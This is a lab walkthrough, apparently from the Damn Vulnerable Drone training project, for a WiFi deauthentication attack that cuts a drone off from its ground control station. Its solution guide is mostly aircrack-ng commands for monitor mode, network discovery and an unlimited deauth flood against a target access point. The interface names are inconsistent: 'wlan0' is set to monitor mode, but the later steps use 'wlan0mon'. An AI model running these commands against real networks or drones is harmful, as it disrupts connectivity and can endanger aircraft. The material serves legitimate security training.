# Wifi Deauth Attack

**Category:** Denial of Service

**Tagline:** *Disrupting the communication between the Ground Control Station (GCS) and the drone by performing a deauthentication attack on the WiFi network.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Wifi-Deauth-Attack)

---

## Description

A WiFi deauthentication attack targets the communication between two devices on a WiFi network. By sending deauthentication frames to one or both devices, the attacker forces them to disconnect from the network. This can be particularly disruptive for systems that rely on continuous network connectivity, such as drones controlled by a Ground Control Station (GCS) via WiFi.

---

## Resources

- [Aircrack-ng Suite](https://www.aircrack-ng.org/)

---

## Solution Guide

### Step 1. Setup

Install the Aircrack-ng suite:

```bash
sudo apt-get update
sudo apt-get install aircrack-ng
```

### Step 2. Put Interface into Monitor Mode

```bash
sudo ip link set wlan0 down
sudo iw wlan0 set type monitor
sudo ip link set wlan0 up
```

### Step 3. Identify Target Network

```bash
sudo airodump-ng wlan0mon
```

Note the BSSID and channel of `Drone_Wifi`.

### Step 4. Launch Deauth Attack

```bash
sudo aireplay-ng --deauth 0 -a <BSSID> wlan0mon
```

- `--deauth 0` — send deauth frames continuously (0 = unlimited)
- `-a <BSSID>` — target the access point (drone WiFi AP)

> **Note:** Replace `<BSSID>` with the BSSID value identified in Step 3 (e.g., `02:00:00:00:01:00`).
